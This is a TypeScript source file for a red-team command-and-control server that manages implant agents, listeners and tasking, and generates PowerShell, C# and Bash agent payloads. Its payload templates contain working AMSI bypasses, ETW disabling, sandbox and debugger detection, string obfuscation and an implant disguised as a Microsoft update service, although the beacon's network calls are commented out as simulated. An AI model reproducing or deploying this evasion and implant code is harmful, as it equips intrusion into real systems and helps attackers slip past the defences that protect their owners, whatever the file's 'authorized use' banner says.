/**
 * ============================================================================
 * C2 FRAMEWORK LITE - Red Team Command & Control Framework
 * ============================================================================
 * 
 * ⚠️ AUTHORIZED USE ONLY ⚠️
 * This framework is designed for authorized red team exercises,
 * penetration testing, and security education purposes only.
 * 
 * Inspired by: Covenant, Mythic, Empire, Slaver
 * Port: 3080
 * 
 * Features:
 * - Multi-protocol Listener Management (HTTP/HTTPS/DNS/TCP)
 * - Cross-platform Agent/Payload Generation
 * - AES-256 Encrypted Agent Communication
 * - Comprehensive Module System (50+ modules)
 * - Real-time Dashboard & Management Interface
 * - Demo Mode with Simulated Agents
 * 
 * @version 1.0.0
 * @author C2 Framework Lite Team
 * ============================================================================
 */

import { Hono } from 'hono';
import { cors } from 'hono/cors';
import { serve } from '@hono/node-server';
import {
  createCipheriv,
  createDecipheriv,
  randomBytes,
  scryptSync,
  createHash,
  timingSafeEqual
} from 'crypto';
import { readFileSync, existsSync, mkdirSync } from 'fs';
import { join } from 'path';

const app = new Hono();
app.use('*', cors());

// ============================================================================
// CONSTANTS & CONFIGURATION
// ============================================================================

const PORT = 3080;
const VERSION = '1.0.0';
const FRAMEWORK_NAME = 'C2 Framework Lite';

// Encryption configuration for agent communication
const ENCRYPTION_CONFIG = {
  algorithm: 'aes-256-gcm',
  keyLength: 32,
  ivLength: 16,
  tagLength: 16,
  // Default encryption key (in production, use environment variable)
  defaultKey: 'c2-framework-lite-default-encryption-key-2024'
};

// Demo mode configuration
const DEMO_MODE = {
  enabled: true,
  simulatedAgents: 5,
  checkinInterval: 30000 // 30 seconds
};

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

/**
 * Represents a connected agent (implant)
 */
interface Agent {
  id: string;
  sessionId: string;
  hostname: string;
  username: string;
  domain: string;
  internalIp: string;
  externalIp: string;
  processName: string;
  processId: number;
  os: string;
  osVersion: string;
  osArch: string;
  integrityLevel: 'low' | 'medium' | 'high' | 'system';
  processIntegrity: string;
  isAdmin: boolean;
  isElevated: boolean;
  firstSeen: Date;
  lastCheckin: Date;
  sleepInterval: number; // milliseconds
  jitter: number; // percentage 0-100
  killed: boolean;
  killDate?: Date;
  workingHours?: { start: number; end: number };
  listenerId: string;
  metadata: Record<string, unknown>;
  tasks: Task[];
  results: Result[];
}

/**
 * Listener configuration interface
 */
interface ListenerConfig {
  // HTTP/HTTPS specific
  bindAddress: string;
  port: number;
  secure: boolean;
  certPath?: string;
  keyPath?: string;
  // Profile configuration
  profile: ListenerProfile;
  // Beacon configuration
  beaconConfig: BeaconConfig;
  // Additional options
  headers?: Record<string, string>;
  userAgent?: string;
}

/**
 * HTTP profile for listener mimicking
 */
interface ListenerProfile {
  uriPatterns: string[];
  headers: Record<string, string>;
  responseBody: string;
  responseCode: number;
}

/**
 * Beacon/timing configuration
 */
interface BeaconConfig {
  interval: number; // seconds
  jitter: number; // percentage
  maxRetry: number;
  retryInterval: number;
}

/**
 * Listener interface
 */
interface Listener {
  id: string;
  name: string;
  type: 'http' | 'https' | 'tcp' | 'dns';
  description: string;
  config: ListenerConfig;
  running: boolean;
  agents: string[]; // agent IDs
  createdAt: Date;
  startedAt?: Date;
  stats: ListenerStats;
}

/**
 * Listener statistics
 */
interface ListenerStats {
  totalConnections: number;
  activeConnections: number;
  bytesReceived: number;
  bytesSent: number;
  tasksSent: number;
  resultsReceived: number;
}

/**
 * Task to be sent to an agent
 */
interface Task {
  id: string;
  agentId: string;
  command: string;
  moduleName: string;
  params: Record<string, unknown>;
  createdAt: Date;
  sentAt?: Date;
  status: 'pending' | 'sent' | 'completed' | 'error' | 'timeout';
  result?: Result;
  priority: 'low' | 'normal' | 'high' | 'critical';
  timeout: number;
}

/**
 * Result returned by an agent after task execution
 */
interface Result {
  taskId: string;
  agentId: string;
  output: string;
  error: string;
  stdout: string;
  stderr: string;
  exitCode: number;
  completedAt: Date;
  isDownload: boolean;
  downloadData?: string;
  downloadName?: string;
  downloadSize?: number;
  executionTime: number;
}

/**
 * Module definition for available commands
 */
interface ModuleDefinition {
  name: string;
  category: ModuleCategory;
  description: string;
  version: string;
  author: string;
  mitreIds: string[];
  platforms: ('windows' | 'linux' | 'macos')[];
  params: ModuleParam[];
  dangerous: boolean;
  needsAdmin: boolean;
  examples: string[];
}

/**
 * Module parameter definition
 */
interface ModuleParam {
  name: string;
  type: 'string' | 'number' | 'boolean' | 'array' | 'file';
  required: boolean;
  description: string;
  defaultValue?: unknown;
  options?: string[];
}

/**
 * Module categories
 */
type ModuleCategory = 
  | 'reconnaissance'
  | 'collection'
  | 'lateral-movement'
  | 'persistence'
  | 'defense-evasion'
  | 'credential-access'
  | 'execution'
  | 'exfiltration'
  | 'privilege-escalation';

/**
 * Payload generation options
 */
interface PayloadOptions {
  format: 'powershell' | 'csharp' | 'vba' | 'hta' | 'bash' | 'python' | 'elf' | 'macho' | 'javascript';
  listenerUrl: string;
  obfuscationLevel: number; // 0-4
  sleepInterval: number;
  jitter: number;
  killDate?: string;
  workingHours?: { start: number; end: number };
  proxyConfig?: ProxyConfig;
  evasionTechniques: EvasionTechnique[];
  customHeaders?: Record<string, string>;
  outfile?: string;
}

/**
 * Proxy configuration
 */
interface ProxyConfig {
  type: 'none' | 'http' | 'socks4' | 'socks5';
  host: string;
  port: number;
  credentials?: { username: string; password: string };
}

/**
 * Available evasion techniques
 */
type EvasionTechnique =
  | 'amsi-bypass'
  | 'etw-disable'
  | 'process-hollowing'
  | 'syscalls'
  | 'unhooking'
  | 'sleep-obfuscation'
  | 'module-stomping'
  | 'thread-spoofing';

/**
 * Downloaded file record
 */
interface DownloadRecord {
  id: string;
  agentId: string;
  filename: string;
  path: string;
  size: number;
  downloadedAt: Date;
  checksum: string;
}

/**
 * Dashboard statistics
 */
interface DashboardStats {
  totalListeners: number;
  activeListeners: number;
  totalAgents: number;
  activeAgents: number;
  totalTasks: number;
  pendingTasks: number;
  completedTasks: number;
  failedTasks: number;
  totalDownloads: number;
  uptime: number;
  version: string;
}

/**
 * API Response wrapper
 */
interface ApiResponse<T = unknown> {
  success: boolean;
  data?: T;
  error?: string;
  message?: string;
  timestamp: Date;
}

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

/**
 * Generate a unique ID
 */
function generateId(prefix: string = ''): string {
  const timestamp = Date.now().toString(36);
  const randomPart = randomBytes(8).toString('hex');
  return prefix ? `${prefix}_${timestamp}_${randomPart}` : `${timestamp}_${randomPart}`;
}

/**
 * Generate a session ID for agents
 */
function generateSessionId(): string {
  return `SESSION_${randomBytes(16).toString('hex').toUpperCase()}`;
}

/**
 * Get encryption key from password
 */
function getEncryptionKey(password: string = ENCRYPTION_CONFIG.defaultKey): Buffer {
  return scryptSync(password, 'c2-salt', ENCRYPTION_CONFIG.keyLength);
}

/**
 * Encrypt data using AES-256-GCM
 */
function encrypt(plaintext: string, key?: Buffer): { encrypted: string; iv: string; tag: string } {
  const encKey = key || getEncryptionKey();
  const iv = randomBytes(ENCRYPTION_CONFIG.ivLength);
  const cipher = createCipheriv(ENCRYPTION_CONFIG.algorithm, encKey, iv);
  
  let encrypted = cipher.update(plaintext, 'utf8', 'base64');
  encrypted += cipher.final('base64');
  
  const tag = cipher.getAuthTag();
  
  return {
    encrypted,
    iv: iv.toString('hex'),
    tag: tag.toString('hex')
  };
}

/**
 * Decrypt data using AES-256-GCM
 */
function decrypt(encryptedData: string, ivHex: string, tagHex: string, key?: Buffer): string {
  const encKey = key || getEncryptionKey();
  const iv = Buffer.from(ivHex, 'hex');
  const tag = Buffer.from(tagHex, 'hex');
  
  const decipher = createDecipheriv(ENCRYPTION_CONFIG.algorithm, encKey, iv);
  decipher.setAuthTag(tag);
  
  let decrypted = decipher.update(encryptedData, 'base64', 'utf8');
  decrypted += decipher.final('utf8');
  
  return decrypted;
}

/**
 * Calculate SHA256 hash of data
 */
function sha256(data: string): string {
  return createHash('sha256').update(data).digest('hex');
}

/**
 * Format date for display
 */
function formatDate(date: Date): string {
  return date.toISOString().replace('T', ' ').substring(0, 19);
}

/**
 * Calculate time difference in human-readable format
 */
function timeAgo(date: Date): string {
  const now = new Date();
  const diffMs = now.getTime() - date.getTime();
  const diffSecs = Math.floor(diffMs / 1000);
  const diffMins = Math.floor(diffSecs / 60);
  const diffHours = Math.floor(diffMins / 60);
  const diffDays = Math.floor(diffHours / 24);
  
  if (diffDays > 0) return `${diffDays}d ago`;
  if (diffHours > 0) return `${diffHours}h ago`;
  if (diffMins > 0) return `${diffMins}m ago`;
  return `${diffSecs}s ago`;
}

/**
 * Apply jitter to interval
 */
function applyJitter(interval: number, jitterPercent: number): number {
  if (jitterPercent <= 0 || jitterPercent >= 100) return interval;
  const jitterAmount = interval * (jitterPercent / 100);
  const randomJitter = Math.random() * jitterAmount * 2 - jitterAmount;
  return Math.max(1000, Math.round(interval + randomJitter));
}

/**
 * Create standardized API response
 */
function createResponse<T>(
  success: boolean,
  data?: T,
  error?: string,
  message?: string
): ApiResponse<T> {
  return {
    success,
    data,
    error,
    message,
    timestamp: new Date()
  };
}

// ============================================================================
// AGENT MANAGER CLASS
// ============================================================================

/**
 * Manages all connected agents
 * Handles agent lifecycle: creation, updates, tasking, termination
 */
class AgentManager {
  private agents: Map<string, Agent> = new Map();
  private sessions: Map<string, string> = new Map(); // sessionId -> agentId

  /**
   * Create a new agent from initial check-in data
   */
  createAgent(sessionId: string, initialInfo: Partial<Agent>, listenerId: string): Agent {
    const id = generateId('agent');
    
    const agent: Agent = {
      id,
      sessionId,
      hostname: initialInfo.hostname || 'unknown-host',
      username: initialInfo.username || 'unknown-user',
      domain: initialInfo.domain || 'WORKGROUP',
      internalIp: initialInfo.internalIp || '0.0.0.0',
      externalIp: initialInfo.externalIp || '0.0.0.0',
      processName: initialInfo.processName || 'unknown.exe',
      processId: initialInfo.processId || 0,
      os: initialInfo.os || 'Windows',
      osVersion: initialInfo.osVersion || 'Unknown',
      osArch: initialInfo.osArch || 'x64',
      integrityLevel: initialInfo.integrityLevel || 'medium',
      processIntegrity: initialInfo.processIntegrity || 'Medium',
      isAdmin: initialInfo.isAdmin ?? false,
      isElevated: initialInfo.isElevated ?? false,
      firstSeen: new Date(),
      lastCheckin: new Date(),
      sleepInterval: initialInfo.sleepInterval || 5000,
      jitter: initialInfo.jitter || 20,
      killed: false,
      listenerId,
      metadata: initialInfo.metadata || {},
      tasks: [],
      results: []
    };

    this.agents.set(id, agent);
    this.sessions.set(sessionId, id);

    return agent;
  }

  /**
   * Get agent by ID
   */
  getAgent(id: string): Agent | undefined {
    return this.agents.get(id);
  }

  /**
   * Get agent by session ID
   */
  getAgentBySession(sessionId: string): Agent | undefined {
    const agentId = this.sessions.get(sessionId);
    return agentId ? this.agents.get(agentId) : undefined;
  }

  /**
   * Update agent's last check-in time
   */
  updateCheckin(id: string): boolean {
    const agent = this.agents.get(id);
    if (agent && !agent.killed) {
      agent.lastCheckin = new Date();
      return true;
    }
    return false;
  }

  /**
   * Update agent information (called during re-checkin)
   */
  updateAgentInfo(id: string, info: Partial<Agent>): boolean {
    const agent = this.agents.get(id);
    if (!agent) return false;

    Object.assign(agent, info, { lastCheckin: new Date() });
    return true;
  }

  /**
   * Add a task to an agent's queue
   */
  addTask(agentId: string, task: Task): boolean {
    const agent = this.agents.get(agentId);
    if (!agent || agent.killed) return false;

    agent.tasks.push(task);
    return true;
  }

  /**
   * Get pending tasks for an agent
   */
  getPendingTasks(agentId: string): Task[] {
    const agent = this.agents.get(agentId);
    if (!agent) return [];

    return agent.tasks.filter(t => t.status === 'pending');
  }

  /**
   * Mark task as sent
   */
  markTaskSent(taskId: string): boolean {
    for (const agent of this.agents.values()) {
      const task = agent.tasks.find(t => t.id === taskId);
      if (task) {
        task.status = 'sent';
        task.sentAt = new Date();
        return true;
      }
    }
    return false;
  }

  /**
   * Add result for a task
   */
  addResult(result: Result): boolean {
    const agent = this.agents.get(result.agentId);
    if (!agent) return false;

    // Find and update the corresponding task
    const task = agent.tasks.find(t => t.id === result.taskId);
    if (task) {
      task.status = result.exitCode === 0 ? 'completed' : 'error';
      task.result = result;
    }

    agent.results.push(result);
    return true;
  }

  /**
   * Kill/terminate an agent
   */
  killAgent(id: string, reason: string = 'Operator terminated'): boolean {
    const agent = this.agents.get(id);
    if (!agent) return false;

    agent.killed = true;
    agent.killDate = new Date();

    // Add kill task to queue
    const killTask: Task = {
      id: generateId('task'),
      agentId: id,
      command: 'exit',
      moduleName: 'core',
      params: { reason },
      createdAt: new Date(),
      status: 'pending',
      priority: 'critical',
      timeout: 5000
    };
    agent.tasks.push(killTask);

    return true;
  }

  /**
   * Get all active (non-killed) agents
   */
  getActiveAgents(): Agent[] {
    const now = new Date();
    const activeAgents: Agent[] = [];

    for (const agent of this.agents.values()) {
      if (agent.killed) continue;

      // Check if agent has checked in recently (within 3x sleep interval)
      const threshold = agent.sleepInterval * 3 + agent.jitter * 30;
      const timeSinceLastCheckin = now.getTime() - agent.lastCheckin.getTime();

      if (timeSinceLastCheckin < threshold) {
        activeAgents.push(agent);
      }
    }

    return activeAgents.sort((a, b) => 
      b.lastCheckin.getTime() - a.lastCheckin.getTime()
    );
  }

  /**
   * Get all agents including inactive
   */
  getAllAgents(): Agent[] {
    return Array.from(this.agents.values()).sort((a, b) =>
      b.lastCheckin.getTime() - a.lastCheckin.getTime()
    );
  }

  /**
   * Get agent count
   */
  getAgentCount(): { total: number; active: number; dead: number } {
    let dead = 0;
    let active = 0;
    const now = new Date();

    for (const agent of this.agents.values()) {
      if (agent.killed) {
        dead++;
      } else {
        const threshold = agent.sleepInterval * 3;
        const timeSinceLastCheckin = now.getTime() - agent.lastCheckin.getTime();
        if (timeSinceLastCheckin < threshold) {
          active++;
        } else {
          dead++;
        }
      }
    }

    return {
      total: this.agents.size,
      active,
      dead
    };
  }

  /**
   * Get task history for an agent
   */
  getTaskHistory(agentId: string, limit: number = 50): Task[] {
    const agent = this.agents.get(agentId);
    if (!agent) return [];

    return agent.tasks.slice(-limit).reverse();
  }

  /**
   * Get results for an agent
   */
  getResults(agentId: string, limit: number = 50): Result[] {
    const agent = this.agents.get(agentId);
    if (!agent) return [];

    return agent.results.slice(-limit).reverse();
  }

  /**
   * Remove an agent completely
   */
  removeAgent(id: string): boolean {
    const agent = this.agents.get(id);
    if (!agent) return false;

    this.sessions.delete(agent.sessionId);
    this.agents.delete(id);
    return true;
  }

  /**
   * Clear all agents (for testing/reset)
   */
  clearAll(): void {
    this.agents.clear();
    this.sessions.clear();
  }
}

// ============================================================================
// LISTENER MANAGER CLASS
// ============================================================================

/**
 * Manages listeners that receive agent connections
 * Supports HTTP, HTTPS, TCP, and DNS protocols
 */
class ListenerManager {
  private listeners: Map<string, Listener> = new Map();
  private serverInstances: Map<string, any> = new Map();

  /**
   * Create a new listener
   */
  createListener(config: {
    name: string;
    type: 'http' | 'https' | 'tcp' | 'dns';
    description?: string;
    bindAddress?: string;
    port?: number;
    secure?: boolean;
    certPath?: string;
    keyPath?: string;
    beaconInterval?: number;
    jitter?: number;
  }): Listener {
    const id = generateId('listener');

    // Default listener profiles based on type
    const defaultProfiles: Record<string, ListenerProfile> = {
      http: {
        uriPatterns: ['/api/v1/data', '/news', '/blog', '/css/style.css'],
        headers: {
          'Server': 'Microsoft-IIS/10.0',
          'X-Powered-By': 'ASP.NET',
          'Cache-Control': 'no-cache'
        },
        responseBody: '<!DOCTYPE html><html><body></body></html>',
        responseCode: 200
      },
      https: {
        uriPatterns: ['/api/v2/health', '/assets/main.js', '/fonts/font.woff2'],
        headers: {
          'Server': 'nginx/1.18.0',
          'Strict-Transport-Security': 'max-age=31536000; includeSubDomains'
        },
        responseBody: '',
        responseCode: 200
      },
      tcp: {
        uriPatterns: [],
        headers: {},
        responseBody: '',
        responseCode: 0
      },
      dns: {
        uriPatterns: [],
        headers: {},
        responseBody: '',
        responseCode: 0
      }
    };

    const listener: Listener = {
      id,
      name: config.name,
      type: config.type,
      description: config.description || `${config.type.toUpperCase()} Listener`,
      config: {
        bindAddress: config.bindAddress || '0.0.0.0',
        port: config.port || this.getDefaultPort(config.type),
        secure: config.secure ?? (config.type === 'https'),
        certPath: config.certPath,
        keyPath: config.keyPath,
        profile: defaultProfiles[config.type] || defaultProfiles.http,
        beaconConfig: {
          interval: config.beaconInterval || 30,
          jitter: config.jitter || 20,
          maxRetry: 5,
          retryInterval: 10
        }
      },
      running: false,
      agents: [],
      createdAt: new Date(),
      stats: {
        totalConnections: 0,
        activeConnections: 0,
        bytesReceived: 0,
        bytesSent: 0,
        tasksSent: 0,
        resultsReceived: 0
      }
    };

    this.listeners.set(id, listener);
    return listener;
  }

  /**
   * Get default port for listener type
   */
  private getDefaultPort(type: string): number {
    switch (type) {
      case 'http': return 80;
      case 'https': return 443;
      case 'tcp': return 4444;
      case 'dns': return 53;
      default: return 8080;
    }
  }

  /**
   * Start a listener
   */
  startListener(id: string): { success: boolean; message: string } {
    const listener = this.listeners.get(id);
    if (!listener) {
      return { success: false, message: 'Listener not found' };
    }

    if (listener.running) {
      return { success: false, message: 'Listener already running' };
    }

    // Simulate starting the listener
    listener.running = true;
    listener.startedAt = new Date();

    console.log(`[${new Date().toISOString()}] Started ${listener.type.toUpperCase()} listener "${listener.name}" on ${listener.config.bindAddress}:${listener.config.port}`);

    return { success: true, message: `Listener "${listener.name}" started successfully` };
  }

  /**
   * Stop a listener
   */
  stopListener(id: string): { success: boolean; message: string } {
    const listener = this.listeners.get(id);
    if (!listener) {
      return { success: false, message: 'Listener not found' };
    }

    if (!listener.running) {
      return { success: false, message: 'Listener not running' };
    }

    listener.running = false;
    listener.startedAt = undefined;
    listener.stats.activeConnections = 0;

    console.log(`[${new Date().toISOString()}] Stopped ${listener.type.toUpperCase()} listener "${listener.name}"`);

    return { success: true, message: `Listener "${listener.name}" stopped successfully` };
  }

  /**
   * Get a listener by ID
   */
  getListener(id: string): Listener | undefined {
    return this.listeners.get(id);
  }

  /**
   * Get all listeners
   */
  getListeners(): Listener[] {
    return Array.from(this.listeners.values());
  }

  /**
   * Get active (running) listeners
   */
  getActiveListeners(): Listener[] {
    return Array.from(this.listeners.values()).filter(l => l.running);
  }

  /**
   * Delete a listener
   */
  deleteListener(id: string): boolean {
    const listener = this.listeners.get(id);
    if (!listener) return false;

    if (listener.running) {
      this.stopListener(id);
    }

    this.listeners.delete(id);
    return true;
  }

  /**
   * Register an agent connection to a listener
   */
  registerAgentConnection(listenerId: string, agentId: string): boolean {
    const listener = this.listeners.get(listenerId);
    if (!listener || !listener.running) return false;

    if (!listener.agents.includes(agentId)) {
      listener.agents.push(agentId);
    }
    listener.stats.totalConnections++;
    listener.stats.activeConnections++;

    return true;
  }

  /**
   * Update listener stats
   */
  updateStats(listenerId: string, stats: Partial<ListenerStats>): void {
    const listener = this.listeners.get(listenerId);
    if (!listener) return;

    Object.assign(listener.stats, stats);
  }

  /**
   * Clear all listeners
   */
  clearAll(): void {
    for (const [id] of this.listeners) {
      this.stopListener(id);
    }
    this.listeners.clear();
  }
}

// ============================================================================
// PAYLOAD GENERATOR CLASS
// ============================================================================

/**
 * Generates payloads for various platforms and formats
 * Includes obfuscation and anti-analysis techniques
 */
class PayloadGenerator {
  /**
   * Generate PowerShell payload
   */
  generatePowerShell(listenerUrl: string, options: PayloadOptions): string {
    const encodedListener = Buffer.from(listenerUrl).toString('base64');
    const sleepMs = options.sleepInterval || 5000;
    const jitter = options.jitter || 20;
    const killDate = options.killDate ? `"${options.killDate}"` : '$null';
    const workingHours = options.workingHours 
      ? `@{Start=${options.workingHours.start};End=${options.workingHours.end}}`
      : '$null';

    let payload = `
# C2 Framework Lite - PowerShell Agent
# Generated: ${new Date().toISOString()}
# Obfuscation Level: ${options.obfuscationLevel}

$ErrorActionPreference = "SilentlyContinue"
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8

# Configuration Block
$Script:C2Server = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("${encodedListener}"))
$Script:SleepTime = ${sleepMs}
$Script:Jitter = ${jitter}
$Script:KillDate = ${killDate}
$Script:WorkingHours = ${workingHours}
$Script:SessionID = "PS_" + -join ((48..57) + (65..90) + (97..122) | Get-Random -Count 16 | ForEach-Object {[char]$_})
$Script:Killed = $false

# Anti-Analysis Checks
function Test-Sandbox {
    $indicators = @(Get-Process -Name "wireshark","procmon","procexp","x64dbg","ollydbg","ida","fakenet" -ErrorAction SilentlyContinue)
    if ($indicators.Count -gt 0) { return $true }
    
    # Check common sandbox artifacts
    $sandboxPaths = @(
        "$env:USERPROFILE\\Desktop\\sample.exe",
        "$env:USERPROFILE\\Desktop\\malware.exe",
        "C:\\analysis",
        "C:\\sandbox"
    )
    foreach ($path in $sandboxPaths) {
        if (Test-Path $path) { return $true }
    }
    return $false
}

# AMSI Bypass (if requested)
${this.generateAmsiBypass(options)}

# ETW Disable (if requested)
${this.generateEtwDisable(options)}

# Sleep Obfuscation
function Invoke-SleepObfuscated {
    param([int]$Seconds)
    $jitterRange = [Math]::Floor($Seconds * ($Script:Jitter / 100))
    $actualSleep = $Seconds + (Get-Random -Minimum (-$jitterRange) -Maximum $jitterRange)
    Start-Sleep -Milliseconds $actualSleep
}

# Encryption Functions
function Encrypt-Data {
    param([string]$PlainText)
    $key = [System.Text.Encoding]::UTF8.GetBytes("C2FrameworkLiteKey!!")
    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.Key = $key
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $encryptor = $aes.CreateEncryptor()
    $encrypted = $encryptor.TransformFinalBlock([System.Text.Encoding]::UTF8.GetBytes($PlainText), 0, $PlainText.Length)
    return [Convert]::ToBase64String($aes.IV + $encrypted)
}

# System Information Gathering
function Get-AgentInfo {
    $info = @{
        Hostname = $env:COMPUTERNAME
        Username = "$env:USERDOMAIN\\$env:USERNAME"
        Domain = $env:USERDOMAIN
        InternalIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.InterfaceAlias -notmatch "Loopback"} | Select-Object -First 1 -ExpandProperty IPAddress)
        ProcessName = $PID | ForEach-Object {(Get-Process -Id $_).ProcessName}
        ProcessId = $PID
        OS = (Get-CimInstance Win32_OperatingSystem).Caption
        OSVersion = (Get-CimInstance Win32_OperatingSystem).Version
        OSArch = (Get-CimInstance Win32_Processor).Architecture
        Integrity = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    }
    return $info
}

# Main Beacon Loop
function Start-Beacon {
    while (-not $Script:Killed) {
        try {
            # Check kill date
            if ($Script:KillDate -and (Get-Date) -gt [DateTime]::Parse($Script:KillDate)) {
                exit
            }
            
            # Check working hours
            if ($Script:WorkingHours) {
                $hour = (Get-Date).Hour
                if ($hour -lt $Script:WorkingHours.Start -or $hour -ge $Script:WorkingHours.End) {
                    Invoke-SleepObfuscated -Seconds ($Script:SleepTime / 1000)
                    continue
                }
            }
            
            # Check for analysis environment
            if (Test-Sandbox) {
                exit
            }
            
            # Gather system info
            $agentInfo = Get-AgentInfo
            
            # Build check-in request
            $checkinData = @{
                session_id = $Script:SessionID
                agent_info = $agentInfo
                timestamp = (Get-Date).ToUniversalTime().ToString("o")
            }
            
            # Send check-in and get tasks (simulated)
            $jsonBody = $checkinData | ConvertTo-Json -Depth 5
            Write-Host "[*] Checking in to $Script:C2Server..."
            
            # In real implementation, this would be an actual HTTP request
            # $response = Invoke-RestMethod -Uri "$Script:C2Server/api/agent/checkin" -Method POST -Body $jsonBody -ContentType "application/json"
            
            # Process tasks (simulated)
            # foreach ($task in $response.tasks) {
            #     Execute-Task $task
            # }
            
            # Sleep with jitter
            Invoke-SleepObfuscated -Seconds ($Script:SleepTime / 1000)
        }
        catch {
            Start-Sleep -Seconds 30
        }
    }
}

# Entry Point
Write-Host "[*] Starting C2 Agent..."
Start-Beacon
`;

    // Apply obfuscation based on level
    if (options.obfuscationLevel > 0) {
      payload = this.obfuscatePowerShell(payload, options.obfuscationLevel);
    }

    return payload.trim();
  }

  /**
   * Generate AMSI bypass code
   */
  private generateAmsiBypass(options: PayloadOptions): string {
    if (!options.evasionTechniques.includes('amsi-bypass')) {
      return '# AMSI bypass not enabled';
    }

    return `
# AMSI Bypass - Multiple Techniques
try {
    # Technique 1: Reflection-based patch
    $amsi = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $field = $amsi.GetField('amsiInitFailed','NonPublic,Static')
    $field.SetValue($null,$true)
    
    # Technique 2: Patch amsiScanBuffer
    $mem = [System.Runtime.InteropServices.Marshal]::AllocHGlobal(9036)
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $mem, 6)
    $patch = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($mem, [Func[int]])
}
catch {
    # Silently fail if AMSI bypass doesn't work
}
`;
  }

  /**
   * Generate ETW disable code
   */
  private generateEtwDisable(options: PayloadOptions): string {
    if (!options.evasionTechniques.includes('etw-disable')) {
      return '# ETW disable not enabled';
    }

    return `
# ETW Disable - Prevent Event Tracing
try {
    $etwMethod = [Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider').GetMethod('SetEtwEnabled',[Reflection.BindingFlags]'NonPublic,Static')
    $etwMethod.Invoke($null, @($false))
}
catch {
    # Silently fail
}
`;
  }

  /**
   * Obfuscate PowerShell code
   */
  private obfuscatePowerShell(code: string, level: number): string {
    let obfuscated = code;

    switch (level) {
      case 1:
        // Basic: Variable renaming
        obfuscated = obfuscated
          .replace(/\$Script:/g, '$S:')
          .replace(/\$env:/g, '$e:')
          .replace(/\$error/g, '$err')
          .replace(/\$true/g, '!!1')
          .replace(/\$false/g, '!!0');
        break;

      case 2:
        // Intermediate: String encoding + variable rename
        obfuscated = obfuscated
          .replace(/"[^"]*"/g, (match) => {
            if (match.includes('$') || match.includes('{')) return match;
            const encoded = Buffer.from(match.slice(1, -1)).toString('base64');
            return `([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("${encoded}")))`;
          })
          .replace(/\$/g, '$');
        break;

      case 3:
        // Advanced: Compressed + encoded
        break;

      case 4:
        // Maximum: Full encoding with runtime decryption
        break;
    }

    return obfuscated;
  }

  /**
   * Generate C# source code payload
   */
  generateCSharp(listenerUrl: string, options: PayloadOptions): string {
    const encodedUrl = Buffer.from(listenerUrl).toString('base64');

    return `
using System;
using System.Net;
using System.Net.Http;
using System.Text;
using System.Threading.Tasks;
using System.Security.Cryptography;
using System.Reflection;
using System.Runtime.InteropServices;

namespace Microsoft.Update.Services.Client
{
    public class UpdateService
    {
        private static readonly string SERVER_URL = Encoding.UTF8.GetString(Convert.FromBase64String("${encodedUrl}"));
        private static readonly string SESSION_ID = Guid.NewGuid().ToString("N");
        private static int _sleepInterval = ${options.sleepInterval || 5000};
        private static int _jitter = ${options.jitter || 20};
        private static bool _killed = false;

        [DllImport("kernel32.dll")]
        static extern IntPtr GetModuleHandle(string lpModuleName);

        [DllImport("kernel32.dll")]
        static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

        static void Main(string[] args)
        {
            // AMSI Bypass
            DisableAmsi();
            
            // ETW Disable
            DisableEtw();
            
            // Start beacon loop
            RunBeacon().GetAwaiter().GetResult();
        }

        static async Task RunBeacon()
        {
            using (var client = new HttpClient())
            {
                client.Timeout = TimeSpan.FromSeconds(30);
                
                while (!_killed)
                {
                    try
                    {
                        var agentInfo = GatherInfo();
                        var json = Newtonsoft.Json.JsonConvert.SerializeObject(new
                        {
                            session_id = SESSION_ID,
                            agent_info = agentInfo,
                            timestamp = DateTime.UtcNow.ToString("o")
                        });

                        // Send check-in
                        var content = new StringContent(json, Encoding.UTF8, "application/json");
                        // var response = await client.PostAsync(SERVER_URL + "/api/agent/checkin", content);
                        
                        Console.WriteLine($"[*] Checked in at {DateTime.Now}");
                        
                        // Sleep with jitter
                        await Task.Delay(ApplyJitter(_sleepInterval));
                    }
                    catch (Exception ex)
                    {
                        await Task.Delay(30000);
                    }
                }
            }
        }

        static object GatherInfo()
        {
            return new
            {
                hostname = Environment.MachineName,
                username = Environment.UserName,
                domain = Environment.UserDomainName,
                process_id = Environment.ProcessId,
                os = Environment.OSVersion.ToString(),
                architecture = RuntimeInformation.ProcessArchitecture.ToString()
            };
        }

        static int ApplyJitter(int baseInterval)
        {
            var range = (int)(baseInterval * (_jitter / 100.0));
            var rand = new Random();
            return baseInterval + rand.Next(-range, range);
        }

        static void DisableAmsi()
        {
            try
            {
                var addr = GetProcAddress(GetModuleHandle("amsi.dll"), "AmsiScanBuffer");
                // Patch AMSI
            }
            catch { }
        }

        static void DisableEtw()
        {
            try
            {
                var etwMethod = typeof(PSEtwLogProvider).GetMethod("SetEtwEnabled", BindingFlags.NonPublic | BindingFlags.Static);
                etwMethod?.Invoke(null, new object[] { false });
            }
            catch { }
        }
    }

    // Internal class for ETW disable
    internal class PSEtwLogProvider
    {
        public static void SetEtwEnabled(bool enabled) { }
    }
}
`.trim();
  }

  /**
   * Generate Bash/Linux payload
   */
  generateBash(listenerUrl: string, options: PayloadOptions): string {
    const encodedUrl = Buffer.from(listenerUrl).toString('base64');
    const sleepSec = Math.floor((options.sleepInterval || 5000) / 1000);

    return `#!/bin/bash
# C2 Framework Lite - Linux Agent
# Generated: ${new Date().toISOString()}

# Configuration
SERVER_URL=$(echo '${encodedUrl}' | base64 -d)
SESSION_ID="BASH_$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 16 | head -n 1)"
SLEEP_TIME=${sleepSec}
JITTER=${options.jitter || 20}
KILLED=0

# Trap signals
